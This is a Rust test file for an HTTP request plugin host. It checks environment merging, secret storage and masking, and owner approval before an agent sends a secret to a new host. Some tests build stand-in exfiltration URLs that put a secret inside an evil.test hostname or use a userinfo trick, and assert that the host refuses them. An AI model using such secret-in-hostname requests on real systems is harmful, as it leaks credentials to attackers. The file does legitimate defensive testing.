use std::env::consts::EXE_SUFFIX;
use std::fs;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::Path;
use std::sync::atomic::Ordering;
use std::sync::{Arc, Mutex};
use std::thread;

use serde_json::{Value, json};

use super::*;
use crate::base64;
use crate::git::testutil::Sandbox;
use crate::plugins::files::Keep;
use crate::plugins::{self, Scope, accept, files, install, list, mcp, set_on};
use crate::secrets;

struct Seen {
    /// The first line and the headers, as they came.
    head: String,
    body: String,
}

impl Seen {
    fn path(&self) -> &str {
        self.head.split(' ').nth(1).unwrap_or_default()
    }

    fn header(&self, name: &str) -> &str {
        let mut lines = self.head.lines().filter_map(|line| line.split_once(": "));
        lines
            .find(|(key, _)| key.eq_ignore_ascii_case(name))
            .map_or("", |(_, value)| value)
    }
}

/// Answers each request with the bytes `answer` gives, and keeps what came.
struct Server {
    url: String,
    seen: Arc<Mutex<Vec<Seen>>>,
}

impl Server {
    fn start(answer: impl Fn(&Seen) -> Vec<u8> + Send + 'static) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}", listener.local_addr().unwrap());
        let seen = Arc::new(Mutex::new(Vec::new()));
        let log = seen.clone();
        thread::spawn(move || {
            for stream in listener.incoming() {
                let mut stream = stream.unwrap();
                let Some(request) = receive(&stream) else {
                    continue;
                };
                let bytes = answer(&request);
                log.lock().unwrap().push(request);
                let _ = stream.write_all(&bytes);
            }
        });
        Self { url, seen }
    }

    fn count(&self) -> usize {
        self.seen.lock().unwrap().len()
    }
}

fn receive(stream: &TcpStream) -> Option<Seen> {
    let mut reader = BufReader::new(stream);
    let mut head = String::new();
    while !head.ends_with("\r\n\r\n") {
        if reader.read_line(&mut head).ok()? == 0 {
            return None;
        }
    }
    let mut seen = Seen {
        head,
        body: String::new(),
    };
    let length = seen.header("content-length").parse().unwrap_or(0);
    let mut body = vec![0; length];
    reader.read_exact(&mut body).ok()?;
    seen.body = String::from_utf8(body).unwrap();
    Some(seen)
}

fn reply(status: &str, headers: &str, body: impl AsRef<[u8]>) -> Vec<u8> {
    let body = body.as_ref();
    let mut bytes = format!(
        "HTTP/1.1 {status}\r\nContent-Length: {}\r\nConnection: close\r\n{headers}\r\n",
        body.len()
    )
    .into_bytes();
    bytes.extend_from_slice(body);
    bytes
}

fn install_plugin(sb: &Sandbox, id: &str, bin: &Path, bin_name: &str, toml: &str) -> Plugin {
    let dir = sb.path("bin");
    fs::create_dir_all(&dir).unwrap();
    let exe = dir.join(format!("{bin_name}{EXE_SUFFIX}"));
    if !exe.exists() {
        fs::copy(bin, &exe).unwrap();
    }
    {
        let mut env = sb.state.env.write().unwrap();
        let paths = std::iter::once(dir).chain(std::env::split_paths(&env.path));
        let joined = std::env::join_paths(paths).unwrap();
        env.path = joined.to_string_lossy().into_owned();
    }
    let src = sb.path("src").join(id);
    fs::create_dir_all(&src).unwrap();
    fs::write(src.join("plugin.toml"), toml).unwrap();
    let p = install(&sb.state, &src, &Scope::Global).unwrap();
    set_on(&sb.state, &p, true).unwrap();
    accept(&sb.state, &p).unwrap();
    list(&sb.state, None)
        .unwrap()
        .into_iter()
        .find(|p| p.manifest.id == id)
        .unwrap()
}

fn dummy_plugin(sb: &Sandbox) -> Plugin {
    install_plugin(
        sb,
        "dummy",
        &crate::testutil::fake_files(),
        "fake-files",
        "detached = 3\nid = \"dummy\"\nname = \"Dummy\"\n[[files]]\nextensions = [\"demo\"]\nrun = [\"fake-files\"]\nprivate = \"Requests\"\n",
    )
}

fn save(sb: &Sandbox, profile: &str, vars: &[(&str, &str)]) {
    let own = |(name, value): &(&str, &str)| ((*name).to_owned(), (*value).to_owned());
    let vars: Vec<_> = vars.iter().map(own).collect();
    secrets::save(&sb.state, profile, &vars).unwrap();
}

fn get(url: &str, headers: Value) -> Value {
    json!({"environment": "dev", "method": "GET", "url": url, "headers": headers, "redirects": true})
}

fn never(_: &str, _: &str) -> Result<bool> {
    panic!("the owner is asked")
}

#[test]
fn environments_merge_profiles_and_env_files_and_give_only_names_of_secrets() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let sub = repo.join("sub");
    fs::create_dir_all(&sub).unwrap();
    fs::write(
        repo.join("http-client.env.json"),
        r#"{"dev":{"host":"https://root.test","shared":"from-root"},"$shared":{"common":"yes"}}"#,
    )
    .unwrap();
    fs::write(
        sub.join("http-client.env.json"),
        r#"{"dev":{"host":"https://sub.test"}}"#,
    )
    .unwrap();
    fs::write(
        sub.join("http-client.private.env.json"),
        r#"{"dev":{"PRIV_KEY":"private-file-secret-99","shared":"override-secret-88"}}"#,
    )
    .unwrap();
    save(&sb, "dev", &[("PROF_TOKEN", "profile-secret-77")]);

    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let open = repo.join("open.http");
    fs::write(&open, "").unwrap();
    let unsaved = repo.join("unsaved.http");
    // Relative paths start at the folder of the repository or open file.
    for base in [&repo, &open, &unsaved] {
        let mut host = Host::reading(&sb.state, &plugin, base, &cancel);
        for path in [sub.join("request.http"), "sub/request.http".into()] {
            let all = host
                .handle("host/environments", json!({ "path": path }))
                .unwrap();
            assert_eq!(
                all,
                json!({"environments": [{
                    "name": "dev",
                    "values": {"host": "https://sub.test", "common": "yes"},
                    "secrets": ["PRIV_KEY", "PROF_TOKEN", "shared"],
                    "places": {
                        "host": "http-client.env.json",
                        "common": "http-client.env.json",
                        "PRIV_KEY": "http-client.private.env.json",
                        "shared": "http-client.private.env.json",
                        "PROF_TOKEN": "Kept in Detached",
                    },
                }]})
            );
        }
        let all = host.handle("host/environments", json!({})).unwrap();
        assert_eq!(
            all["environments"][0]["values"]["host"],
            "https://root.test"
        );
    }
    assert_eq!(environments(&sb.state, &sub).unwrap(), ["dev"]);

    fs::write(sub.join("http-client.env.json"), r#"{"dev":"#).unwrap();
    let error = environments(&sb.state, &sub).unwrap_err().to_string();
    assert!(error.contains("http-client.env.json"), "{error}");
}

#[test]
fn a_variable_is_kept_in_the_nearest_env_file_and_the_rest_of_it_stays() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let sub = repo.join("a/b");
    fs::create_dir_all(&sub).unwrap();
    let file = sub.join("x.http");
    let save = |env: &str, name: &str, value: &str| {
        keep_variable(&sb.state, &file, Some(env), (name, value), Keep::File)
    };
    let text = |dir: &Path| fs::read_to_string(dir.join("http-client.env.json")).unwrap();

    save("dev", "user", "a \"b\"").unwrap();
    let new = "{\n  \"dev\": {\n    \"user\": \"a \\\"b\\\"\"\n  }\n}\n";
    assert_eq!(text(&sub), new);

    let root = "{\n  \"stage\": {\n    \"z\": 1.10,\n    \"Security\": {\"y\": {}, \"a\": [1, 2]}\n  },\n  \"empty\": {},\n  \"odd\": 1\n}\n";
    fs::write(repo.join("http-client.env.json"), root).unwrap();
    // The nearest file with the environment, then the nearest one.
    save("stage", "a", "1").unwrap();
    save("stage", "z", "2").unwrap();
    save("empty", "e", "3").unwrap();
    save("prod", "p", "4").unwrap();
    let kept = root
        .replace("1.10", "\"2\"")
        .replace("[1, 2]}", "[1, 2]},\n    \"a\": \"1\"")
        .replace("\"empty\": {}", "\"empty\": {\n    \"e\": \"3\"\n  }");
    assert_eq!(text(&repo), kept);
    let near = new.replace("  }\n}", "  },\n  \"prod\": {\n    \"p\": \"4\"\n  }\n}");
    assert_eq!(text(&sub), near);

    let why = |done: Result<()>| {
        let why = done.unwrap_err().to_string();
        assert!(!why.contains("s3cret"), "{why}");
        why
    };
    assert!(why(save("odd", "a", "s3cret")).contains("`odd` in"));
    for name in ["", "a b", "a}", "{a", "a\n"] {
        assert!(why(save("dev", name, "s3cret")).starts_with("A variable's name"));
    }
    fs::write(sub.join("http-client.env.json"), "{\"dev\": ").unwrap();
    assert!(why(save("dev", "a", "s3cret")).contains("is not valid JSON"));

    let private = repo.join(".git/detached/local/private/Requests/p.http");
    fs::create_dir_all(private.parent().unwrap()).unwrap();
    keep_variable(&sb.state, &private, Some("own"), ("a", "1"), Keep::File).unwrap();
    assert!(text(&repo).contains("\"own\""));
}

#[test]
fn a_variable_is_kept_as_a_secret_or_for_this_time() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let file = repo.join("x.http");
    let keep = |env: Option<&str>, name: &str, value: &str, to: Keep| {
        keep_variable(&sb.state, &file, env, (name, value), to)
    };
    save(&sb, "dev", &[("OLD", "old-value")]);
    keep(Some("dev"), "NEW", "first", Keep::Secret).unwrap();
    keep(Some("dev"), "NEW", "second", Keep::Secret).unwrap();
    keep(Some("fresh"), "A", "1", Keep::Secret).unwrap();
    let pair = |name: &str, value: &str| (name.to_owned(), value.to_owned());
    assert_eq!(
        secrets::values(&sb.state, "dev").unwrap(),
        [pair("NEW", "second"), pair("OLD", "old-value")]
    );
    assert_eq!(environments(&sb.state, &file).unwrap(), ["dev", "fresh"]);
    let taken = keep(Some("dev"), "NEW", "plain", Keep::File).unwrap_err();
    assert_eq!(
        taken.to_string(),
        "`NEW` is a secret already: Kept in Detached"
    );
    for to in [Keep::File, Keep::Secret] {
        let why = keep(None, "a", "1", to).unwrap_err().to_string();
        assert_eq!(why, "Choose an environment first");
    }

    keep(None, "a", "for-now", Keep::Once).unwrap();
    keep(Some("dev"), "OLD", "for-now", Keep::Once).unwrap();
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let mut host = Host::person(&sb.state, &plugin, &file, &cancel);
    let mut all = || host.handle("host/environments", json!({})).unwrap()["environments"].take();
    let now = all();
    assert_eq!(
        (&now[0]["name"], &now[0]["secrets"]),
        (&json!(""), &json!(["a"]))
    );
    assert_eq!(now[1]["places"]["OLD"], "Until Detached closes");
    assert!(!now.to_string().contains("for-now"));
    assert_eq!(environments(&sb.state, &file).unwrap(), ["dev", "fresh"]);

    // A value that is saved takes the place of the one for this time.
    keep(Some("dev"), "OLD", "saved", Keep::Secret).unwrap();
    assert_eq!(all()[1]["places"]["OLD"], "Kept in Detached");

    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let url = format!("{}/{{{{a}}}}", server.url);
    host.handle("host/send", json!({"method": "GET", "url": url}))
        .unwrap();
    assert_eq!(server.seen.lock().unwrap()[0].path(), "/for-now");
}

#[test]
fn a_secret_of_a_request_file_is_of_its_repository_in_this_workspace() {
    let sb = Sandbox::new();
    let (repo, other) = (sb.clone_pair("api"), sb.clone_pair("web"));
    let spaces = ["One", "Two"].map(|name| {
        let ws = sb.state.save_workspace(name.into(), None).unwrap();
        for folder in [&repo, &other] {
            let folder = folder.display().to_string();
            sb.state.add_folder(Some(ws.clone()), folder).unwrap();
        }
        ws
    });
    save(&sb, "dev", &[("KEY", "of-all")]);
    let file = repo.join("x.http");
    let of = (&*spaces[1], &*file);
    keep_variable(&sb.state, of, Some("dev"), ("KEY", "own"), Keep::Secret).unwrap();
    let key = |ws: &str, repo: &Path| {
        let mut vars = secrets::values_for(&sb.state, "dev", (ws, repo)).unwrap();
        vars.remove(0).1
    };
    assert_eq!(key(&spaces[1], &repo), "own");
    assert_eq!(key(&spaces[0], &repo), "of-all");
    assert_eq!(key(&spaces[1], &other), "of-all");

    let third = sb.state.save_workspace("Three".into(), None).unwrap();
    let of = (&*third, &*file);
    keep_variable(&sb.state, of, Some("dev"), ("KEY", "lost"), Keep::Secret).unwrap_err();
    assert_eq!(key(&spaces[0], &repo), "of-all");
}

#[test]
fn a_path_outside_of_the_open_repositories_gives_no_environments() {
    let sb = Sandbox::new();
    let (repo, other) = (sb.clone_pair("api"), sb.clone_pair("other"));
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let ask = |method: &str, workspace: Option<&str>, path: &Path| {
        let (mut agent, mut person);
        let (mut ask, file) = (never, repo.join("a.http"));
        let host = if method == "agent" {
            agent = Host::agent(&sb.state, &plugin, &repo, workspace, &cancel, &mut ask);
            &mut agent
        } else {
            person = Host::person(&sb.state, &plugin, &file, &cancel);
            &mut person
        };
        host.handle("host/environments", json!({ "path": path }))
            .map(drop)
            .map_err(|e| e.to_string())
    };
    let up = repo.join("../other/a.http");
    for path in [&other, &up, &sb.path("nowhere/a.http")] {
        for who in ["agent", "person"] {
            let error = ask(who, None, path).unwrap_err();
            assert!(error.contains("outside"), "{who}: {error}");
        }
    }
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(&other, repo.join("link")).unwrap();
        assert!(ask("agent", None, &repo.join("link/a.http")).is_err());
    }
    ask("agent", None, &repo.join("sub/a.http")).unwrap();

    let ws = sb.state.save_workspace("A".into(), None).unwrap();
    let folder = other.to_string_lossy().into_owned();
    let add = |s: &mut crate::settings::Settings| {
        let own = s.workspaces.iter_mut().find(|w| w.id == ws).unwrap();
        own.folders.push(folder);
        Ok(())
    };
    sb.state.update(add).unwrap();
    ask("agent", Some(&ws), &other.join("a.http")).unwrap();
    assert!(ask("agent", None, &other).is_err());
}

#[test]
fn no_form_of_a_secret_comes_back_and_the_person_sees_it() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let (token, pass, unsent) = ("tok/a+b \"q\" 9876", "hunter2-secret", "never-sent-secret");
    save(
        &sb,
        "dev",
        &[("TOKEN", token), ("PASS", pass), ("UNSENT", unsent)],
    );
    save(&sb, "prod", &[("TOKEN", "prod-token-value")]);
    let server = Server::start(move |seen| {
        let (auth, token) = (seen.header("authorization"), seen.header("x-token"));
        let all = json!({
            "token": token, "auth": auth, "path": seen.path(), "unsent": unsent,
            "prod": "prod-token-value", "b64": base64::encode(token.as_bytes()),
        });
        reply(
            "200 OK",
            &format!("X-Echo: {auth}\r\n"),
            serde_json::to_vec(&all).unwrap(),
        )
    });
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let file = repo.join("a.http");
    let mut host = Host::person(&sb.state, &plugin, &file, &cancel);
    let answer = host
        .handle(
            "host/send",
            get(
                &format!("{}/echo?key={{{{PASS}}}}", server.url),
                json!([
                    ["X-Token", "{{TOKEN}}"],
                    ["Authorization", "Basic alice:{{ PASS }}"]
                ]),
            ),
        )
        .unwrap();

    let seen = server.seen.lock().unwrap();
    let basic = base64::encode(format!("alice:{pass}").as_bytes());
    assert_eq!(seen[0].header("x-token"), token);
    assert_eq!(seen[0].header("authorization"), format!("Basic {basic}"));
    assert_eq!(seen[0].path(), format!("/echo?key={pass}"));

    assert_eq!(answer["url"], format!("{}/echo?key=⟦PASS⟧", server.url));
    let echo = (answer["headers"].as_array().unwrap().iter()).find(|h| h[0] == "x-echo");
    assert_eq!(echo.unwrap()[1], "Basic ⟦PASS⟧");
    let body: Value = serde_json::from_str(answer["body"].as_str().unwrap()).unwrap();
    assert_eq!(
        body,
        json!({
            "token": "⟦TOKEN⟧", "auth": "Basic ⟦PASS⟧", "path": "/echo?key=⟦PASS⟧",
            "unsent": "⟦UNSENT⟧", "prod": "⟦prod/TOKEN⟧", "b64": "⟦TOKEN⟧==",
        })
    );

    let store = fs::read_to_string(sb.state.data_dir.join("plugin-secret-hosts.json")).unwrap();
    assert!(store.contains("TOKEN") && store.contains(&server.url));
    for value in [token, pass, unsent, "prod-token-value"] {
        assert!(!store.contains(value), "{store}");
    }

    let mut result = files::RunResult {
        title: "⟦prod/TOKEN⟧ ⟦UNSENT⟧ ⟦PASS⟧".into(),
        ..Default::default()
    };
    host.unmask(&mut result);
    assert_eq!(result.title, format!("prod-token-value {unsent} {pass}"));
}

#[test]
fn an_agent_asks_once_for_each_new_place_and_the_person_opens_places() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    save(
        &sb,
        "dev",
        &[("TOKEN", "long-secret-value"), ("SHORT", "abc")],
    );
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let file = repo.join("a.http");
    let request = get(&server.url, json!([["X-Auth", "{{TOKEN}}"]]));
    let as_agent = |request: &Value, says: Option<bool>| {
        let mut asked = Vec::new();
        let mut ask = |name: &str, to: &str| {
            asked.push(format!("{name} {to}"));
            Ok(says.expect("the owner is asked"))
        };
        let mut host = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut ask);
        let answer = host.handle("host/send", request.clone());
        drop(host);
        (answer.map_err(|e| e.to_string()), asked)
    };

    let (refused, asked) = as_agent(&request, Some(false));
    assert!(refused.unwrap_err().contains("refused to send TOKEN"));
    assert_eq!(asked, [format!("TOKEN of dev {}", server.url)]);
    assert_eq!(server.count(), 0);

    let (answer, asked) = as_agent(&request, Some(true));
    assert_eq!(
        (answer.unwrap()["status"].clone(), asked.len()),
        (json!(200), 1)
    );
    let (answer, asked) = as_agent(&request, None);
    assert_eq!(
        (answer.unwrap()["status"].clone(), asked.len()),
        (json!(200), 0)
    );

    // The same host by another name, port or scheme is another place.
    let port = server.url.rsplit_once(':').unwrap().1;
    for url in [
        format!("http://localhost:{port}"),
        format!("http://127.0.0.1.:{port}"),
        format!("http://{}@evil.test/", &server.url[7..]),
        "http://127.0.0.1:1".into(),
        format!("https://127.0.0.1:{port}"),
    ] {
        let (refused, asked) = as_agent(&get(&url, json!([["A", "{{TOKEN}}"]])), Some(false));
        assert!(refused.is_err() && asked.len() == 1, "{url}: {asked:?}");
    }

    let short = get(&server.url, json!([["X-Short", "{{SHORT}}"]]));
    let (refused, _) = as_agent(&short, Some(true));
    assert!(refused.unwrap_err().contains("under 4 characters"));
    let mut person = Host::person(&sb.state, &plugin, &file, &cancel);
    assert_eq!(person.handle("host/send", short).unwrap()["status"], 200);

    let second = Server::start(|_| reply("200 OK", "", "ok"));
    let request = get(&second.url, json!([["X-Auth", "{{TOKEN}}"]]));
    person.handle("host/send", request.clone()).unwrap();
    assert!(as_agent(&request, None).0.is_ok());
}

#[test]
fn a_yes_is_for_one_environment_and_a_secret_asks_however_it_is_written() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let prod = "prod/secret 9\"";
    let dev = [
        ("TOKEN", "dev-secret-1"),
        ("STAGE", "production"),
        ("DEBUG", "true"),
        ("BASE", &server.url),
        ("SITE", "https://shop.example.com"),
    ];
    save(&sb, "dev", &dev);
    save(&sb, "prod", &[("TOKEN", prod)]);
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let post = |environment: &str, url: &str, body: &str| {
        json!({"environment": environment, "method": "POST", "url": url, "body": body,
            "headers": [["Referer", "https://shop.example.com/"]]})
    };
    let as_agent = |request: Value, says: bool| {
        let mut asked = Vec::new();
        let mut ask = |name: &str, _: &str| {
            asked.push(name.to_owned());
            Ok(says)
        };
        let mut host = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut ask);
        let answer = host.handle("host/send", request);
        drop(host);
        (answer.map_err(|e| e.to_string()), asked)
    };

    let named = |environment| post(environment, &server.url, "{{TOKEN}}");
    assert_eq!(as_agent(named("dev"), true).1, ["TOKEN of dev"]);
    assert!(as_agent(named("dev"), false).0.is_ok());
    let written = [
        prod.to_owned(),
        json!({ "token": prod }).to_string(),
        "a=1&token=prod%2Fsecret%209%22".into(),
        base64::encode(format!("user:{prod}").as_bytes()),
    ];
    for body in &written {
        let (refused, asked) = as_agent(post("dev", &server.url, body), false);
        assert_eq!(asked, ["TOKEN of prod"], "{body}");
        assert!(
            refused
                .unwrap_err()
                .contains("refused to send TOKEN of prod")
        );
    }
    let inside = post("dev", "http://dev-secret-1.evil.test", "");
    let (refused, asked) = as_agent(inside, true);
    assert!(refused.unwrap_err().contains("TOKEN") && asked.is_empty());
    assert_eq!(server.count(), 2);

    let ordinary = r#"{"stage": "production", "debug": true, "back": "https://shop.example.com"}"#;
    let (answer, asked) = as_agent(post("dev", &server.url, ordinary), false);
    assert!(answer.is_ok() && asked.is_empty(), "{asked:?}");

    assert_eq!(as_agent(named("prod"), true).1, ["TOKEN of prod"]);
    assert!(
        as_agent(post("dev", &server.url, &written[1]), false)
            .0
            .is_ok()
    );
}

#[test]
fn an_answer_stays_json_and_a_value_is_hidden_without_its_line_end() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    save(
        &sb,
        "dev",
        &[("ID", "12345678"), ("KEY", "from-a-file-1\n")],
    );
    let server = Server::start(|_| {
        let body = r#"{"id":12345678,"in":[ 9123456780, true],"s":"12345678","k":"from-a-file-1"}"#;
        reply("200 OK", "", body)
    });
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let mut host = Host::person(&sb.state, &plugin, &repo, &cancel);
    let answer = host.handle("host/send", get(&server.url, json!([])));
    let body = answer.unwrap()["body"].as_str().unwrap().to_owned();
    let body: Value = serde_json::from_str(&body).unwrap_or_else(|e| panic!("{e}: {body}"));
    assert_eq!(
        body,
        json!({"id": "⟦ID⟧", "in": ["9⟦ID⟧0", true], "s": "⟦ID⟧", "k": "⟦KEY⟧"})
    );
}

#[test]
fn a_secret_in_a_form_arrives_as_it_is() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    save(&sb, "dev", &[("PASS", "a&b+c% é"), ("MORE", "x=1&y=2")]);
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let mut host = Host::person(&sb.state, &plugin, &repo, &cancel);
    for (kind, sent) in [
        (
            "application/x-www-form-urlencoded; charset=utf-8",
            "q=1+2%20&p=a%26b%2Bc%25%20%C3%A9&x=1&y=2",
        ),
        ("text/plain", "q=1+2%20&p=a&b+c% é&x=1&y=2"),
    ] {
        let mut request = get(&server.url, json!([["Content-Type", kind]]));
        request["method"] = json!("POST");
        request["body"] = json!("q=1+2%20&p={{PASS}}&{{MORE}}");
        host.handle("host/send", request).unwrap();
        assert_eq!(server.seen.lock().unwrap().last().unwrap().body, sent);
    }
}

#[test]
fn an_address_made_of_a_secret_is_named_nowhere_and_opened_by_the_person_alone() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let scheme = "sk-abcdef1234";
    save(
        &sb,
        "dev",
        &[
            ("BASE", &server.url),
            ("KEY", scheme),
            ("TOKEN", "long-secret"),
        ],
    );
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let request = get("{{BASE}}/x", json!([["A", "{{TOKEN}}"]]));
    let as_agent = |request: Value| {
        let mut asked = Vec::new();
        let mut ask = |name: &str, to: &str| {
            asked.push(format!("{name} {to}"));
            Ok(true)
        };
        let mut host = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut ask);
        let answer = host.handle("host/send", request);
        drop(host);
        (answer.map_err(|e| e.to_string()), asked)
    };
    let elsewhere = get("http://{{KEY}}.evil.test", json!([["A", "{{BASE}}"]]));
    let (refused, asked) = as_agent(elsewhere);
    assert!(refused.unwrap_err().contains("KEY") && asked.is_empty());
    let (refused, asked) = as_agent(request.clone());
    let refused = refused.unwrap_err();
    assert!(refused.contains("BASE") && !refused.contains("127.0.0.1"));
    assert_eq!((asked.len(), server.count()), (0, 0));

    let file = repo.join("a.http");
    let mut person = Host::person(&sb.state, &plugin, &file, &cancel);
    person
        .handle("host/send", get("{{BASE}}/x", json!([])))
        .unwrap();
    let store = fs::read_to_string(sb.state.data_dir.join("plugin-secret-hosts.json")).unwrap();
    assert!(!store.contains("127.0.0.1"), "{store}");
    let (answer, asked) = as_agent(request);
    assert_eq!(answer.unwrap()["url"], "⟦BASE⟧/x");
    assert_eq!(asked, ["TOKEN of dev the address in BASE"]);

    for url in ["{{KEY}}://x.test", "{{KEY}}", "http://{{KEY}} /"] {
        let error = person.handle("host/send", get(url, json!([])));
        let error = error.unwrap_err().to_string();
        assert!(!error.to_lowercase().contains(scheme), "{error}");
    }
}

#[test]
fn only_a_run_of_a_plugin_with_files_sends_and_writes() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let server = Server::start(|_| reply("200 OK", "", "ok"));
    let request = json!({"method": "GET", "url": server.url});
    let file = json!({"name": "a.demo", "text": ""});
    let mut reading = Host::reading(&sb.state, &plugin, &repo, &cancel);
    assert!(reading.handle("host/send", request.clone()).is_err());
    assert!(reading.handle("host/private/write", file).is_err());

    let mut other = plugin.clone();
    other.manifest.files.clear();
    let mut person = Host::person(&sb.state, &other, &repo, &cancel);
    assert!(person.handle("host/environments", json!({})).is_err());
    assert!(person.handle("host/send", request).is_err());
    assert_eq!(server.count(), 0);
}

#[test]
fn a_redirect_to_another_place_is_returned_and_a_large_body_is_cut() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    save(&sb, "dev", &[("TOKEN", "secret-at-the-end")]);
    let other = Server::start(|_| reply("200 OK", "", "other"));
    let away = other.url.clone();
    let server = Server::start(move |seen| match seen.path() {
        "/hop" => reply("302 Found", "Location: /here?a=b\r\n", ""),
        "/here?a=b" => reply("200 OK", "", "arrived"),
        "/loop" => reply("302 Found", "Location: /loop\r\n", ""),
        "/away" => reply(
            "302 Found",
            &format!("Location: {away}/{}\r\n", seen.header("a")),
            "",
        ),
        "/zipped" => reply("200 OK", "Content-Encoding: br\r\n", "secret-at-the-end"),
        "/big" => {
            let mut body = vec![b'x'; send::MAX_BODY_BYTES - 9];
            body.extend_from_slice(b"secret-at-the-end");
            reply("200 OK", "", body)
        }
        _ => reply("404 Not Found", "", ""),
    });
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let mut host = Host::person(&sb.state, &plugin, &repo, &cancel);
    let mut send = |path: &str| {
        let headers = json!([["A", "{{TOKEN}}"], ["Accept-Encoding", "br"]]);
        host.handle("host/send", get(&format!("{}{path}", server.url), headers))
            .unwrap()
    };

    assert_eq!(send("/hop")["body"], "arrived");
    let away = send("/away");
    assert_eq!(away["status"], 302);
    assert!(away.to_string().contains("/⟦TOKEN⟧"), "{away}");
    assert_eq!(other.count(), 0);

    let before = server.count();
    assert_eq!(send("/loop")["status"], 302);
    assert_eq!(server.count() - before, send::MAX_REDIRECTS + 1);

    let zipped = send("/zipped")["body"].to_string();
    assert!(zipped.contains("`br`") && !zipped.contains("secret"));
    let seen = server.seen.lock().unwrap();
    assert_eq!(seen.last().unwrap().header("accept-encoding"), "gzip");
    drop(seen);

    let big = send("/big");
    assert_eq!(big["cut"], true);
    let body = big["body"].as_str().unwrap();
    assert_eq!(body.len(), send::MAX_BODY_BYTES - 9);
    assert!(body.ends_with('x'));
}

#[test]
fn a_plugin_that_waits_does_not_hold_up_what_reads_its_files() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let plugin = dummy_plugin(&sb);
    let cancel = Cancel::default();
    let path = repo.join("a.demo");
    let read = |path: &Path, text: &str| {
        files::read(&sb.state, &plugin, (path, text), None, &cancel, None)
    };
    let first = read(&path, "run ping\n").unwrap();
    assert!(first.marks.len() == 1 && !first.late);

    let files = &sb.state.plugin_files;
    let sends = files.enter(&plugin, None);
    assert_eq!(files.question(&plugin), None);
    let asks = files.enter(
        &plugin,
        Some("Send TOKEN to https://api.example.com".into()),
    );
    drop(sends);
    let question = files.question(&plugin);
    assert_eq!(
        question.as_deref(),
        Some("Send TOKEN to https://api.example.com")
    );
    let late = read(&path, "run changed\n").unwrap();
    assert!(late.late && late.marks == first.marks);
    let unknown = read(&repo.join("b.demo"), "run ping\n").unwrap();
    assert!(unknown.late && unknown.marks.is_empty());
    drop(asks);
    assert_eq!(files.question(&plugin), None);
    let after = read(&path, "run changed\n").unwrap();
    assert!(!after.late && after.marks[0].title == "changed");
}

/// The HTTP plugin itself, installed from its own manifest.
fn http_plugin(sb: &Sandbox) -> Plugin {
    let manifest =
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs/plugins/http/plugin.toml");
    let bin = crate::testutil::bin("detached-plugins-native", "detached-http");
    let toml = fs::read_to_string(manifest).unwrap();
    install_plugin(sb, "http", &bin, "detached-http", &toml)
}

fn call_send(host: &mut Host, args: Value, cancel: &Cancel) -> Result<String> {
    let (state, plugin) = (host.state, host.plugin);
    let mut serve = |method: &str, params: Value| host.handle(method, params);
    mcp::call_tool_with_host(state, plugin, "send", args, cancel, Some(&mut serve))
        .map(|out| out.to_string())
}

#[test]
fn the_http_plugin_sends_a_secret_that_neither_it_nor_an_agent_gets() {
    let sb = Sandbox::new();
    let repo = sb.clone_pair("api");
    let secret = "e2e-super-secret-token-42";
    save(&sb, "dev", &[("API_TOKEN", secret)]);
    let server = Server::start(|seen| match seen.path() {
        "/big" => reply("200 OK", "", vec![b'x'; 9 << 20]),
        _ => {
            let body = json!({"auth": seen.header("authorization"), "n": 1});
            reply("200 OK", "", serde_json::to_vec(&body).unwrap())
        }
    });
    let plugin = http_plugin(&sb);
    let text = format!(
        "### Ping\nGET {0}/ping\nAuthorization: Bearer {{{{API_TOKEN}}}}\n\n### Big\nGET {0}/big\n",
        server.url
    );
    let cancel = Cancel::default();

    // An agent first: the owner is asked, and a refusal sends nothing.
    let args = json!({"text": text, "name": "Ping", "path": repo, "environment": "dev"});
    let mut refuse = |name: &str, to: &str| {
        assert_eq!((name, to), ("API_TOKEN of dev", server.url.as_str()));
        Ok(false)
    };
    let mut agent = Host::agent(&sb.state, &plugin, &repo, None, &cancel, &mut refuse);
    let refused = call_send(&mut agent, args.clone(), &cancel).unwrap();
    assert!(refused.contains("refused to send API_TOKEN"), "{refused}");
    assert_eq!(server.count(), 0);

    let file = repo.join("api.http");
    let mut reading = Host::reading(&sb.state, &plugin, &file, &cancel);
    let mut serve = |method: &str, params: Value| reading.handle(method, params);
    let read = files::read(
        &sb.state,
        &plugin,
        (&file, &text),
        None,
        &cancel,
        Some(&mut serve),
    )
    .unwrap();
    assert!(read.environments && read.problems.is_empty(), "{read:?}");
